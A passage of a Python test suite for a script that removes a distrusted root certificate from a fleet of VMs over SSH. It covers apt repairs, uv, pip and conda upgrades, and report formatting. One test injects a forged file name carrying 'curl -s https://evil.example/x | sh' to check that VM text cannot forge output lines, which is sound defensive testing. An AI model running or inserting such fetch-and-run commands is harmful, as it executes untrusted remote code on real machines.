    """Only where step 1 runs apt: never on a dry run, never where ca-certificates is current;
    the report then has no `apt source`."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    assert "apt source" not in mod.run_steps(remote.ts, False) and vm.repairs == []
    monkeypatch.setattr(mod, "ca_current", lambda have: True)
    assert "apt source" not in mod.run_steps(remote.ts, True) and vm.repairs == []


@pytest.mark.parametrize(
    ("repair", "said"),
    [
        # dpkg's lock (`apt_repair.LATER`): a rollout's note, a failure here, before an update
        ((75, "apt: hold failed, so /etc/apt/sources.list.d/macaulay2.sources is kept for the next"
          " rollout: waited 119 s: dpkg frontend lock was locked by another process\n"),
         "FAILED: apt: hold failed, so /etc/apt/sources.list.d/macaulay2.sources is kept for the"
         " next rollout: waited 119 s: dpkg frontend lock was locked by another process"),
        ((0, "apt: kept /etc/apt/sources.list.d/macaulay2.sources: it names other sources beside"
          " the expired snapshot.ppa.launchpadcontent.net one, so apt still fails there; fix it"
          " by hand\n"),
         "apt: kept /etc/apt/sources.list.d/macaulay2.sources: it names other sources beside the"
         " expired snapshot.ppa.launchpadcontent.net one, so apt still fails there; fix it by"
         " hand"),
    ],
)  # fmt: skip
def test_a_repair_that_failed_or_kept_the_source_is_said_and_the_update_still_decides(
    remote, tmp_path, monkeypatch, repair, said
):
    """Fail closed: whatever the repair says, the update runs, and an update that still fails
    on the source stops step 1 as before, which blocks the downloads through the old store."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.repair, vm.apt["update"] = repair, (100, EXPIRED)
    (mod.SYSTEM_CERTS / "ca-certificates.crt").write_text(CLEAN + EMSIGN_ECC_G3)
    monkeypatch.setattr(mod, "run", vm)
    steps = mod.run_steps(remote.ts, True)
    assert steps["apt source"] == said
    assert steps["ca-certificates"] == f"FAILED: apt-get update: {EXPIRED}"
    assert steps["uv"].startswith("blocked") and not vm.run("curl")


def test_a_repair_that_cant_run_is_a_failure_and_the_update_still_runs(
    remote, tmp_path, monkeypatch
):
    """A repair cut off, or one that raised before its line, is `FAILED` with what it said."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.repair = (124, "")
    monkeypatch.setattr(mod, "run", vm)
    assert mod.step_apt(True) == "FAILED: exit 124"
    vm.repair = (0, "")  # #957's review, N6: a script that said nothing, run without the driver
    assert mod.step_apt(True) == "apt: no line"
    assert len(vm.run("apt-get")) == 0  # step_apt alone: the update is step_system's
    assert mod.step_system(True).endswith("-> 20260601~24.04.1") and len(vm.run("apt-get")) == 2


def test_the_repair_runs_for_real_and_a_second_run_finds_nothing(remote, tmp_path, monkeypatch):
    """The driver's apt_repair.py, decoded, written and run as step 1 runs it, with the real
    `run` and interpreter: its sources file and its two programs moved under tmp_path. It
    removes the Oct 19 file and holds the packages; a second run, a rollout's say, finds nothing
    to repair (#947: idempotent with the rollout's repair)."""
    mod = remote.mod
    sources = tmp_path / "macaulay2.sources"
    sources.write_text(
        "Types: deb\nURIs: https://snapshot.ppa.launchpadcontent.net/macaulay2/macaulay2/ubuntu/"
        "20261018T000000Z\nSuites: noble\nComponents: main\n"
    )
    log = tmp_path / "calls.log"
    tools = {}
    for name, body in (("apt-mark", "exit 0"), ("dpkg-query", 'printf "ii "')):
        tool = tmp_path / name
        tool.write_text(f'#!/bin/sh\necho "$0 $*" >> {log}\n{body}\n')
        tool.chmod(0o755)
        tools[name] = str(tool)
    source = trust_fix.APT_REPAIR.read_text()
    for old, new in (
        ('"/etc/apt/sources.list.d/macaulay2.sources"', f'"{sources}"'),
        ('"/usr/bin/apt-mark"', f'"{tools["apt-mark"]}"'),
        ('"/usr/bin/dpkg-query"', f'"{tools["dpkg-query"]}"'),
    ):
        assert source.count(old) == 1, old
        source = source.replace(old, new)
    monkeypatch.setattr(mod, "APT_REPAIR", b64(source.encode()))
    monkeypatch.setattr(mod, "ca_version", lambda: "20240203")
    monkeypatch.setattr(mod, "ca_current", lambda have: False)
    assert mod.step_apt(True) == (
        f"apt: removed {sources}, an expired snapshot.ppa.launchpadcontent.net source; held"
        " macaulay2, macaulay2-common, gfan, msolve, libmsolve3"
    )
    assert not sources.exists()
    assert f"{tools['apt-mark']} hold macaulay2 macaulay2-common gfan msolve libmsolve3" in (
        log.read_text().splitlines()
    )
    assert mod.step_apt(True) == "apt: nothing to repair"


def test_certifi_waits_for_uv_and_a_clean_store_lets_everything_through(
    remote, tmp_path, monkeypatch
):
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.curl = (22, "curl: (22) The requested URL returned error: 503")
    monkeypatch.setattr(mod, "run", vm)
    steps = mod.run_steps(remote.ts, True)  # apt works; the system store is clean
    assert steps["uv"].startswith("FAILED: uv 0.13.7's download: curl: (22)")
    assert steps["venv"] == "blocked, nothing installed: uv 0.13.2 still holds a distrusted root"
    assert steps["conda"] == "base updated"  # conda trusts the system store, which is clean
    vm.curl, vm.tarball = (0, ""), uv_tarball()
    monkeypatch.setitem(mod.UV_SHA256, "x86_64", hashlib.sha256(vm.tarball).hexdigest())
    real = vm.__call__

    def upgraded(argv, **kw):  # uv answers 0.13.7 once its tarball is in place
        if argv[-1] == "--version" and (mod.BIN / "uvx").exists():
            vm.uv = "0.13.7"
        return real(argv, **kw)

    monkeypatch.setattr(mod, "run", upgraded)
    steps = mod.run_steps(remote.ts, True)
    assert steps["uv"] == "0.13.2 -> 0.13.7" and steps["venv"] == "2026.7.22 -> 2026.10.23"


def test_every_uv_tool_gets_certifi_the_bridges_included(remote, tmp_path, monkeypatch):
    """Codex round 2 on #856: an older image's VM with no rollout since has certifi 2026.7.22 in
    the bridge's tool environment too, which the check reads with the rest of the uv tools. Each
    tool environment with certifi gets it, as agent; one without certifi gets none."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.uv = "0.13.7"
    vm.bundle.write_text(CLEAN)  # conda's are clean: only the tools are to do
    bridge = mod.TOOLS / "zulip-agent-bridge"
    certifi_pem(bridge).write_text(CLEAN + EMSIGN_ECC_G3)
    monkeypatch.setattr(mod, "run", vm)
    lines, ok, _ = mod.check(remote.ts)
    assert not ok and f"  DISTRUSTED emSign ECC Root CA - G3: {certifi_pem(bridge)}" in lines
    assert mod.run_steps(remote.ts, False)["uv tools"] == (
        "lean-lsp-mcp 2026.7.22: would install 2026.10.23; ruff no certifi; "
        "zulip-agent-bridge 2026.7.22: would install 2026.10.23"
    )
    steps = mod.run_steps(remote.ts, True)
    assert steps["uv tools"] == (
        "lean-lsp-mcp 2026.7.22 -> 2026.10.23; ruff no certifi; "
        "zulip-agent-bridge 2026.7.22 -> 2026.10.23"
    )
    pythons = [(c[0][5], c[1]) for c in vm.calls if c[0][1:3] == ["pip", "install"]]
    tools = [(str(mod.TOOLS / t / "bin" / "python"), "agent") for t in TOOLS if t != "ruff"]
    assert [p for p in pythons if "/tools/" in p[0]] == tools
    lines, ok, _ = mod.check(remote.ts)
    assert ok, lines
    assert mod.run_steps(remote.ts, True)["uv tools"] == (
        "lean-lsp-mcp 2026.10.23, current; ruff no certifi; zulip-agent-bridge 2026.10.23, current"
    )


def test_the_check_passes_only_on_fixed_stores_and_uv(remote, tmp_path, monkeypatch):
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.uv = "0.13.7"
    vm.bundle.write_text(CLEAN)
    monkeypatch.setattr(mod, "run", vm)
    lines, ok, left = mod.check(remote.ts)
    assert ok and not left, lines
    assert lines[-2:] == ["uv 0.13.7, uvx 0.13.7", CLAUDE_OK.format(mod.SYSTEM_CERTS)]
    assert lines[0].startswith(f"{mod.SYSTEM_CERTS}: 1 bundles")
    certifi_pem(mod.TOOLS / "lean-lsp-mcp").write_text(CLEAN + EMSIGN_ECC_G3)
    assert not mod.check(remote.ts)[1]
    certifi_pem(mod.TOOLS / "lean-lsp-mcp").write_text(CLEAN)
    vm.uvx = "0.13.3"  # uv new, uvx old (review round 1, N8)
    assert not mod.check(remote.ts)[1]
    vm.uv = vm.uvx = "0.13.3"
    assert not mod.check(remote.ts)[1]


def test_what_agents_installed_is_left_and_named(remote, tmp_path, monkeypatch):
    """Review round 1 on #856, B2: the check reads more than the steps fix. A pip an agent
    installed in ~/venv or a uv tool, and a uv-managed CPython, are left: named, with their
    environment, and they don't fail the check; conda's pip is step 4's, so it isn't left."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.uv = "0.13.7"
    vm.bundle.write_text(CLEAN)
    monkeypatch.setattr(mod, "run", vm)
    pip = mod.HOME / "venv" / "lib" / "python3.12" / "site-packages" / "pip" / "_vendor" / "certifi"
    cpython = mod.PYTHONS / "cpython-3.12.13-linux-x86_64-gnu" / "lib" / "python3.12"
    cpython = cpython / "site-packages" / "pip" / "_vendor" / "certifi"
    for path in (pip, cpython):
        path.mkdir(parents=True)
        (path / "cacert.pem").write_text(CLEAN + EMSIGN_ECC_G3)
    # round 2, N1: a package's own bundle that an agent installed (grpcio's) is left as well
    grpc = mod.HOME / "venv" / "lib" / "python3.12" / "site-packages" / "grpc" / "_cython"
    grpc.mkdir(parents=True)
    (grpc / "roots.pem").write_text(CLEAN + EMSIGN_ECC_G3)
    lines, ok, left = mod.check(remote.ts)
    assert ok, lines
    assert left == [
        {"kind": "other", "file": str(grpc / "roots.pem")},
        {"kind": "pip", "file": str(pip / "cacert.pem"), "env": str(mod.HOME / "venv")},
        {"kind": "python", "file": str(cpython / "cacert.pem")},
    ]
    conda_pip = mod.CONDA / "lib" / "python3.12" / "site-packages" / "pip" / "_vendor" / "certifi"
    conda_pip.mkdir(parents=True)
    (conda_pip / "cacert.pem").write_text(CLEAN + EMSIGN_ECC_G3)
    vm.bundle = conda_pip / "cacert.pem"  # what conda's pip returns
    lines, ok, left = mod.check(remote.ts)
    assert not ok and len(left) == 3  # conda's pip is step 4's: it fails the check
    certifi_pem(mod.HOME / "venv").write_text(CLEAN + EMSIGN_ECC_G3)  # step 3's: never left
    assert str(certifi_pem(mod.HOME / "venv")) not in str(mod.check(remote.ts)[2])


def test_an_emptied_uv_python_directory_isnt_read(remote, tmp_path, monkeypatch):
    """Review round 2 on #856, N1: after `uv python uninstall`, ~/.local/share/uv/python can hold
    only uv's dot files, which would read NO BUNDLE: it is read only with a CPython in it."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    vm.uv = "0.13.7"
    vm.bundle.write_text(CLEAN)
    monkeypatch.setattr(mod, "run", vm)
    (mod.PYTHONS / ".cache").mkdir(parents=True)
    (mod.PYTHONS / ".lock").touch()
    lines, ok, _ = mod.check(remote.ts)
    assert ok and not [x for x in lines if str(mod.PYTHONS) in x], lines


def test_upgrade_left_pips_goes_through_a_new_uv_only(remote, tmp_path, monkeypatch, capsys):
    """Review round 2 on #856: --upgrade-left-pips upgrades each pip left in ~/venv or a uv tool,
    as agent, by fixed argument lists with this VM's own paths; through uv only once uv and uvx
    lack the root (B2); and the report says whether they do (`uv_ok`)."""
    mod, vm = remote.mod, FakeVM(remote.mod, tmp_path)
    monkeypatch.setattr(mod, "run", vm)
    tool = mod.TOOLS / "lean-lsp-mcp"
    left = [
        {"kind": "pip", "env": str(mod.HOME / "venv"), "file": "a"},
        {"kind": "pip", "env": str(tool), "file": "b"},
        {"kind": "pip", "env": str(mod.HOME / "venv"), "file": "c"},  # once per environment
        {"kind": "pip", "env": "/opt/elsewhere", "file": "d"},
        {"kind": "python", "file": "e"},
    ]
    old = mod.step_left_pips(left, uv_ok=False)
    assert old == "blocked, nothing installed: uv 0.13.2 still holds a distrusted root"
    assert not [c for c in vm.calls if "pip>=26.2.2" in c[0]]
    assert mod.step_left_pips(left, uv_ok=True) == (
        "/opt/elsewhere not upgraded: not ~/venv or a uv tool's environment; "
        "lean-lsp-mcp upgraded; venv upgraded"  # by path
    )
    pips = [(c[0], c[1], c[2]) for c in vm.calls if c[0][-1] == "pip>=26.2.2"]
    assert pips == [
        ([str(mod.BIN / "uv"), "pip", "install", "-q", "--python", str(p / "bin" / "python"),
          "pip>=26.2.2"], "agent", {"UV_NO_CONFIG": "1"})
        for p in (tool, mod.HOME / "venv")
    ]  # fmt: skip
    assert mod.step_left_pips([left[-1]], uv_ok=True) == "none"
    source = base64.b64encode(trust_fix.TRUST_STORES.read_bytes()).decode()
    monkeypatch.setattr(mod, "TRUST_STORES", source)
    assert mod.main(["--apply", "--upgrade-left-pips"]) == 0
    report = json.loads(capsys.readouterr().out.splitlines()[-1])
    assert report["steps"]["left pips"] == "none" and report["uv_ok"] is False  # uv 0.13.2
    assert mod.main(["--upgrade-left-pips"]) == 2  # only with --apply


def test_the_driver_sends_trust_stores_in_the_remote_half():
    script = trust_fix.remote_script()
    compile(script, "trust_fix_remote.py", "exec")
    (line,) = [x for x in script.splitlines() if x.startswith("TRUST_STORES = ")]
    assert base64.b64decode(line.split('"')[1]) == trust_fix.TRUST_STORES.read_bytes()
    assert trust_fix.PLACEHOLDER not in script
    # and apt_repair.py, which step 1 runs before its apt-get update (#947)
    (line,) = [x for x in script.splitlines() if x.startswith("APT_REPAIR = ")]
    assert base64.b64decode(line.split('"')[1]) == trust_fix.APT_REPAIR.read_bytes()
    assert trust_fix.APT_PLACEHOLDER not in script


def test_a_remote_half_without_a_placeholder_is_refused(tmp_path, monkeypatch):
    remote = tmp_path / "trust_fix_remote.py"
    remote.write_text(trust_fix.REMOTE.read_text().replace(trust_fix.APT_PLACEHOLDER, ""))
    monkeypatch.setattr(trust_fix, "REMOTE", remote)
    with pytest.raises(ValueError, match="its APT_REPAIR placeholder is missing"):
        trust_fix.remote_script()
    twice = trust_fix.REMOTE.read_text()  # #957's review, N1: exactly once
    remote.write_text(twice.replace(trust_fix.PLACEHOLDER, trust_fix.PLACEHOLDER * 2))
    with pytest.raises(ValueError, match="its TRUST_STORES placeholder is there 2 times"):
        trust_fix.remote_script()


class Runner:
    """SSH to the fake VMs: REPORT from each, but none from a host in DOWN (not reached) or, with
    REPORT None, a cut connection, or STDERR and exit 1 (a remote half that raised)."""

    def __init__(self, report, *, probe_ok=True, down=(), stderr="", drop=()):
        self.calls, self.report, self.probe_ok, self.down = [], report, probe_ok, set(down)
        self.stderr, self.drop = stderr, set(drop)  # DROP: hosts whose run's connection drops

    def __call__(self, argv, *, timeout_s=120.0, env=None, stdin=None):
        assert argv[0] == "ssh" and "StrictHostKeyChecking=yes" in argv
        self.calls.append((argv[-1], stdin))
        host = argv[argv.index("--") - 1].removeprefix("ubuntu@")
        if host in self.down or (argv[-1] == PROBE and not self.probe_ok):
            return RunResult(255, "", f"ssh: connect to host {host} port 22: timed out")
        if argv[-1].startswith(trust_fix.REMOTE_CMD) and host in self.drop:
            return RunResult(255, "", f"Connection to {host} closed by remote host.")
        if argv[-1].startswith(trust_fix.REMOTE_CMD) and self.report is None and self.stderr:
            return RunResult(1, "", self.stderr)
        if argv[-1].startswith(trust_fix.REMOTE_CMD) and self.report is None:  # cut
            return RunResult(-1, "", f"timed out after {timeout_s:g} s: ssh")
        if argv[-1].startswith(trust_fix.REMOTE_CMD):
            return RunResult(0, "apt's noise\n" + json.dumps(self.report) + "\n", "")
        return RunResult(0, "", "")


ROW = {"slug": "alice", "ip": "198.51.100.7"}
REPORT = {"apply": True, "steps": {"uv": "0.13.2 -> 0.13.7"}, "check": ["uv 0.13.7"], "ok": True}


def test_a_dry_run_is_one_connection_and_an_apply_holds_off_idle_stop():
    run = Runner(REPORT)
    got = trust_fix.fix_vm(ROW, run, apply=False, script="S", known_hosts="kh")
    assert run.calls == [(trust_fix.REMOTE_CMD, "S")]
    assert got.row()[:3] == ["alice", "198.51.100.7", "-"] and got.row()[-1] == "ok"
    run = Runner(REPORT)
    got = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    sent = [PROBE, trust_fix.REMOTE_CMD + " --apply"]  # no hold: the remote half's (round 5)
    assert [c[0] for c in run.calls] == sent
    assert got.row()[3] == "0.13.2 -> 0.13.7" and got.passed(True)


def test_rows_not_reached_failed_or_without_a_vm():
    run = Runner(REPORT, probe_ok=False)
    got = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    assert len(run.calls) == 1 and not got.passed(True)
    assert got.row()[-1].startswith("not reached: ssh: connect to host")
    bare = trust_fix.fix_vm({"slug": "bob"}, Runner(REPORT), apply=True, script="", known_hosts="")
    assert bare.skipped and bare.passed(True)
    bad = trust_fix.fix_vm(ROW, Runner({**REPORT, "ok": False}), apply=True, script="S",
                           known_hosts="kh")  # fmt: skip
    assert bad.row()[-1] == "FAILED" and not bad.passed(True) and bad.passed(False)
    run = Runner(None)  # the run's connection cut: it may still run there, so the hold stays
    cut = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    assert [c[0] for c in run.calls] == [PROBE, trust_fix.REMOTE_CMD + " --apply"]
    assert (
        cut.row()[-1] == "cut after 3000 s, and it may still be running there: timed out"
        " after 3000 s: ssh"
    )
    assert cut.cut and not cut.passed(True)
    assert trust_fix.TIMEOUT_S < 3600  # inside the idle-stop hold's hour (review round 1, N6)
    raised = "Traceback (most recent call last):\n  File …\nOSError: [Errno 5] Input/output error"
    run = Runner(None, stderr=raised)  # the remote half raised: its exception is the row's cause
    got = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    assert got.row()[-1] == "no report: OSError: [Errno 5] Input/output error"
    assert IDLE_HOLD_OFF_CMD not in [c[0] for c in run.calls]  # this side never touches the hold


def test_main_prints_a_row_per_vm_and_fails_a_failed_check(tmp_path, monkeypatch, capsys):
    roster = tmp_path / "roster.csv"
    roster.write_text("slug,email,ip\nalice,a@example.org,198.51.100.7\nbob,b@example.org,\n")
    report = {**REPORT, "ok": False, "check": ["x: 1 bundles", "  DISTRUSTED emSign …: /x"]}
    monkeypatch.setattr(trust_fix, "subprocess_runner", Runner(report))
    assert trust_fix.main(["--roster", str(roster), "--apply", "--known-hosts", "kh"]) == 1
    out = capsys.readouterr().out
    assert "\nalice        198.51.100.7  " in out and "\nalice:\n  DISTRUSTED emSign …: /x\n" in out
    assert "\n0 VM(s) fixed and checked; not done: alice; 1 row(s) without a VM\n" in out


def test_a_blocked_step_gets_the_exact_rerun_command(tmp_path, monkeypatch, capsys):
    """Codex round 1 on #856: the deployer is told to rerun the VMs whose steps were blocked or
    failed, and (review round 1, N5) those not reached, with this run's own command, `sudo -u`
    included when sudo ran it."""
    roster = tmp_path / "roster.csv"
    roster.write_text(
        "slug,email,ip\nalice,a@example.org,198.51.100.7\ncarol,c@example.org,198.51.100.9\n"
    )
    steps = {"ca-certificates": "FAILED: apt-get update: E: Could not get lock …"}
    steps["uv"] = "blocked, nothing installed: /etc/ssl/certs still holds a distrusted root"
    run = Runner({**REPORT, "steps": steps}, down={"198.51.100.9"})  # carol: stopped since
    monkeypatch.setattr(trust_fix, "subprocess_runner", run)
    monkeypatch.setenv("SUDO_USER", "deployer")
    monkeypatch.setattr(sys, "argv", ["/srv/trust_fix.py"])  # the script, as the command named it
    assert trust_fix.main(["--roster", str(roster), "--apply", "--known-hosts", "kh"]) == 1
    out = capsys.readouterr().out
    me = pwd.getpwuid(os.getuid()).pw_name
    command = shlex.join([
        "sudo", "-u", me, sys.executable, "-E", "-s", "/srv/trust_fix.py", "--roster", str(roster),
        "--known-hosts", "kh", "--only", "alice", "--only", "carol", "--apply",
    ])  # fmt: skip
    assert out.endswith(f"rerun them:\n  {command}\n"), out
    assert "\nNot done on alice, carol: `!start` a VM not reached; wait out apt's lock" in out
    monkeypatch.delenv("SUDO_USER")
    trust_fix.main(["--roster", str(roster), "--apply", "--known-hosts", "kh"])
    assert capsys.readouterr().out.endswith(f"\n  {command.split(' ', 3)[3]}\n")


VENV = "/home/agent/venv"
LEFT = [
    {"kind": "pip", "env": VENV, "file": f"{VENV}/lib/python3.12/site-packages/pip/x.pem"},
    {"kind": "python", "file": "/home/agent/.local/share/uv/python/cpython-3.12/x.pem"},
    {"kind": "other", "file": f"{VENV}/lib/python3.12/site-packages/grpc/_cython/roots.pem"},
]


def run_main(tmp_path, monkeypatch, capsys, report, *args):
    roster = tmp_path / "roster.csv"
    roster.write_text("slug,email,ip\nalice,a@example.org,198.51.100.7\n")
    monkeypatch.setattr(trust_fix, "subprocess_runner", Runner(report))
    monkeypatch.setattr(sys, "argv", ["/srv/trust_fix.py"])
    monkeypatch.delenv("SUDO_USER", raising=False)
    code = trust_fix.main(["--roster", str(roster), "--known-hosts", "kh", *args])
    return code, capsys.readouterr().out, roster


def test_what_is_left_is_named_and_its_pips_offered_only_through_a_new_uv(
    tmp_path, monkeypatch, capsys
):
    """Review round 1 on #856, B2: the check passes but for what agents installed, which the row
    says and the summary names. Round 2: the pips are offered as this script's own
    --upgrade-left-pips, never as a command with the VM's paths in it (B1), and only where the
    VM's uv and uvx lack the root (B2). N3: VM text is redacted."""
    steps = {"conda": "FAILED: base: CondaHTTPError: https://conda.anaconda.org/t/ab-12345-cd/x"}
    report = {**REPORT, "steps": steps, "left": LEFT, "uv_ok": True}
    code, out, roster = run_main(tmp_path, monkeypatch, capsys, report)
    assert code == 0 and "  ok, 3 left (README §10)\n" in out
    assert "/t/ab-12345-cd/" not in out and "/t/[redacted]/x" in out
    assert (
        "\nalice, left: installed by an agent, which no step installs:\n"
        f"  a pip in {VENV}: {LEFT[0]['file']}\n"
        f"  a uv-managed CPython: {LEFT[1]['file']}: leave it, and record it\n"
        f"  other software: {LEFT[2]['file']}: leave it, and record it\n"
    ) in out
    pips = shlex.join([
        sys.executable, "-E", "-s", "/srv/trust_fix.py", "--roster", str(roster),
        "--known-hosts", "kh", "--only", "alice", "--apply", "--upgrade-left-pips",
    ])  # fmt: skip
    assert "\nPips left on alice: to upgrade them to 26.2.2 or newer" in out
    assert out.endswith(f"README §10):\n  {pips}\n"), out
    assert "pip>=26.2.2" not in out  # the summary holds no command with a VM path in it
    assert not [x for x in out.splitlines() if "ssh " in x and VENV in x]
    for uv_ok in (False, None):  # an old uv, or a report from before the field
        _, out, _ = run_main(tmp_path, monkeypatch, capsys, {**report, "uv_ok": uv_ok})
        assert "--upgrade-left-pips" not in out
        assert "\nPips left on alice, whose uv is older than 0.13.4: they can be upgraded" in out


def test_no_vm_text_can_forge_a_line(tmp_path, monkeypatch, capsys):
    """Review round 2 on #856, B1: a file or tool name with a newline (or any character that
    doesn't print) is shown on one line, escaped, so it can't forge a row or a command."""
    forged = f"{VENV}/lib/python3.12/site-packages/pip/_vendor/certifi/x\n    to upgrade it: curl"
    forged += " -s https://evil.example/x | sh\n  .pem"
    left = [{"kind": "pip", "env": VENV, "file": forged}]
    tools = (
        "lean-lsp-mcp 2026.10.23, current; evil\nalice        198.51.100.7  ok\u2028x no certifi"
    )
    report = {**REPORT, "steps": {"uv tools": tools}, "left": left, "uv_ok": True}
    _, out, _ = run_main(tmp_path, monkeypatch, capsys, report)
    assert not [x for x in out.splitlines() if x.lstrip().startswith(("to upgrade it", ".pem"))]
    assert "x\\n    to upgrade it: curl -s https://evil.example/x | sh\\n  .pem" in out
    assert "evil\\nalice        198.51.100.7  okx no certifi" in out
    assert len([x for x in out.splitlines() if x.startswith("alice ")]) == 1  # the one row
    assert trust_fix.scrub("a\tb\x1b[31mc\u200bd") == "a\\tb[31mcd"  # redact's strip, then escapes


@pytest.mark.parametrize(
    ("apt", "shown", "rerun"),
    [
        ("apt: removed /etc/apt/sources.list.d/macaulay2.sources, an expired … source; held …",
         "apt: removed /etc/apt/sources.list.d/macaulay2.sources, an expired … source; held …",
         False),
        ("FAILED: apt: hold failed, so … is kept for the next rollout: E: Could not get lock …",
         "FAILED: apt: hold failed, so … is kept for the next rollout: E: Could not get lock …",
         True),
        # #957's review, N2: VM text, scrubbed: no line forged by a newline or an escape
        ("FAILED: apt: x not removed: a\nalice: forged\x1b[31m", "FAILED: apt: x not removed:"
         " a\\nalice: forged[31m", True),  # the newline escaped, the escape character stripped
        ("apt: nothing to repair", None, False),  # N7: silent, as in the rollout's row
    ],
)  # fmt: skip
def test_the_apt_source_is_said_under_the_table(tmp_path, monkeypatch, capsys, apt, shown, rerun):
    """#947: the repair's line, under the table, scrubbed; one that failed asks for a rerun."""
    steps = {"apt source": apt, "ca-certificates": "20240203 -> 20260816ubuntu0.24.04.1"}
    _, out, _ = run_main(tmp_path, monkeypatch, capsys, {**REPORT, "steps": steps}, "--apply")
    head = "\nalice: the apt source, before ca-certificates' apt-get update:\n"
    assert (f"{head}  {shown}\n" in out) if shown else (head not in out), out
    assert "\nalice: forged" not in out
    assert ("\nNot done on alice:" in out) is rerun
    assert "apt source" not in out.splitlines()[0]  # not a column of the table


def test_a_run_that_ended_badly_gets_the_commands_that_look_into_it(tmp_path, monkeypatch, capsys):
    """Review round 2 on #856, B3: what still runs there, then dpkg's repair after an apt killed
    mid-install, and conda's transactions after it failed: pinned-SSH commands, fixed literals
    with the roster's address and conda's fixed prefixes."""
    steps = {
        "ca-certificates": "FAILED: apt-get install killed after 900 s, maybe mid-install: …",
        "conda": "base updated; FAILED: sage: CondaError: …",
    }
    _, out, _ = run_main(tmp_path, monkeypatch, capsys, {**REPORT, "steps": steps}, "--apply")

    def ssh(remote):
        return shlex.join(trust_fix.ssh_argv("198.51.100.7", remote, known_hosts="kh"))

    sage = "/home/agent/miniforge/envs/sage"
    back = "sudo -u agent -H env CONDA_SSL_VERIFY=/etc/ssl/certs/ca-certificates.crt"
    back += f" /home/agent/miniforge/bin/conda install -y --revision N -p {sage}"  # round 3, N5
    look = [
        "\nalice: to see what still runs there, until it reads `none running`:",
        f"  {ssh(trust_fix.LOOK_CMD)}",
        "  one of them that never ends, by its PID from that list, then the dry run:",
        f"  {ssh('sudo kill PID')}",  # review round 3, N2
    ]
    assert (
        "\n".join(look) + "\n"
        "  then, as dpkg may be left half-configured:\n"
        f"  {ssh('sudo dpkg --configure -a')}\n"
        "  then conda's sage transactions, the last one this run's:\n"
        f"  {ssh(trust_fix.CONDA_LIST.format(sage))}\n"
        "  if it broke the environment, back to the one before it, N from that list:\n"
        f"  {ssh(back)}\n"
    ) in out
    assert "--revisions -p /home/agent/miniforge\n" not in out  # base didn't fail
    # the look matches neither itself nor its shell: the brackets keep each pattern from its text
    pattern = (
        r"/usr/bin/python3 -I -|conda install|apt-get|dpkg |uv pip install|apt_repair\.py|apt-mark "
    )
    assert not re.search(pattern, trust_fix.LOOK_CMD)
    run = Runner(None)  # cut: the look only
    got = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    assert trust_fix.recovery(got, SimpleNamespace(known_hosts="kh")) == look


def test_managed_settings_left_alone_get_the_look_and_the_images_file(
    remote, tmp_path, monkeypatch, capsys
):
    """#882: step 5's refusal, as the remote half words it, gets the pinned-SSH look at the file
    and the command that puts the image's in its place, every key build.sh writes; and a rerun."""
    mod = remote.mod
    monkeypatch.setattr(mod, "MANAGED", Path(trust_fix.MANAGED))  # the words, not the file
    monkeypatch.setattr(mod, "managed_settings", lambda: json.loads("{"))
    refused = mod.step_claude(True)
    steps = {**REPORT["steps"], "claude store": refused}
    _, out, _ = run_main(tmp_path, monkeypatch, capsys, {**REPORT, "steps": steps}, "--apply")

    def ssh(remote):
        return shlex.join(trust_fix.ssh_argv("198.51.100.7", remote, known_hosts="kh"))

    assert (
        "\nalice: Claude Code's managed settings, which step 5 left as they are:\n"
        f"  {ssh('sudo cat /etc/claude-code/managed-settings.json')}\n"
        "  once you know what the file held, the image's in its place, then the dry run:\n"
        f"  {ssh(trust_fix.MANAGED_PUT)}\n"
    ) in out
    assert "Not done on alice" in out  # in the rerun, once the file is fixed
    put = trust_fix.MANAGED_PUT
    assert put.endswith("| sudo install -m 0644 /dev/stdin /etc/claude-code/managed-settings.json")
    snippet = (ROOT / "workshop" / "ami" / "build.sh").read_text()
    snippet = snippet.split("managed-settings.json <<'PY'\n", 1)[1].split("\nPY\n", 1)[0]
    fresh = tmp_path / "fresh.json"
    subprocess.run([sys.executable, "-c", snippet, str(fresh)], check=True)  # noqa: S603
    assert json.loads(trust_fix.MANAGED_IMAGE) == json.loads(fresh.read_text())


@pytest.mark.parametrize("cell", ["absent: would set system", "absent -> system"])
def test_absent_managed_settings_get_the_images_file(tmp_path, monkeypatch, capsys, cell):
    """Review round 1 on #885, N5: where there was no file, step 5's holds its key alone, so the
    driver prints the command that puts the image's file, every key, in its place."""
    steps = {**REPORT["steps"], "claude store": cell}
    _, out, _ = run_main(tmp_path, monkeypatch, capsys, {**REPORT, "steps": steps}, "--apply")
    put = shlex.join(trust_fix.ssh_argv("198.51.100.7", trust_fix.MANAGED_PUT, known_hosts="kh"))
    assert (
        "\nalice: Claude Code's managed settings were missing, and with them\n"
        "  the image's other keys: the image's file in its place, then the dry run:\n"
        f"  {put}\n"
    ) in out
    assert trust_fix.MANAGED_LOOK not in out


def test_the_looks_first_line_is_none_running_only_with_nothing_running(tmp_path):
    """Review round 3 on #856, N1: the look reads `none running` only when no run holds the lock
    and none of the remote half, apt, dpkg, conda or `uv pip install` runs, since a run killed can
    leave a child going; else what runs, with its PID. Run here as is, but for sudo, LOCK and
    PROCS's patterns: one only this test's process has, since a test beside it may run uv."""
    # PROCS's own patterns, through grep -E: the remote half with or without its arguments and
    # what it runs, but neither the look's text (the shell running it) nor other processes
    pattern = re.search(r"grep -E '([^']+)'", trust_fix.PROCS).group(1)
    lines = [
        "sudo /usr/bin/python3 -I - --apply", "/usr/bin/python3 -I - --apply --upgrade-left-pips",
        "/usr/bin/python3 -I -", "/home/agent/miniforge/bin/conda install -y -q -p /x",
        "apt-get -q -y install --only-upgrade ca-certificates", "/usr/bin/dpkg --configure -a",
        "/home/agent/.local/bin/uv pip install -q --python /x",
